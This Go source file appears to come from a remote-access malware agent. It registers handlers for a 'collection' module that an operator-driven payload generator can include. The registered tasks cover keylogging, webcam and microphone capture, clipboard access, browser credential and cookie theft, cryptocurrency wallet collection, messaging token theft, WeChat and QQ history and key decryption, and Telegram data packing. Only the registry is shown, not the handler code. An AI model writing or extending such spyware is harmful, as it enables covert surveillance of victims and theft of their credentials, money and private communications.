//go:build linux || windows || darwin
// +build linux windows darwin

package main

// Task registry: the optional "collection" module (see
// internal/payload/agent_modules.go). The generator drops this file whole
// when the operator excludes the module; every entry point below disappears
// with it and the linker dead-codes the unreferenced handlers.

func init() {
	taskHandlers["clipboard_get"] = handleClipboardGet
	taskHandlers["clipboard_set"] = handleClipboardSet
	taskHandlers["keylogger_start"] = handleKeyloggerStart
	taskHandlers["keylogger_stop"] = handleKeyloggerStop
	taskHandlers["keylogger_dump"] = handleKeyloggerDump
	taskHandlers["webcam"] = handleWebcam
	taskHandlers["mic"] = handleMic
	taskHandlers["media_devices"] = handleMediaDevices
	taskHandlers["browser_history"] = handleBrowserHistory
	taskHandlers["browser_steal"] = handleBrowserSteal
	taskHandlers["wallet_collect"] = handleWalletCollect
	taskHandlers["messaging_token_collect"] = handleMessagingTokenCollect
	taskHandlers["client_exposure_collect"] = handleClientExposureCollect
	taskHandlers["cookie_export"] = handleCookieExport
	taskHandlers["wechat_history"] = handleWeChatHistory
	taskHandlers["qq_contacts"] = handleQQContacts
	taskHandlers["credential_purge"] = handleCredentialPurge
	taskHandlers["telegram_pack"] = handleTelegramPack
	taskHandlers["qq_key_extract"] = handleQQKeyExtract
	taskHandlers["qq_decrypt"] = handleQQDecrypt
}
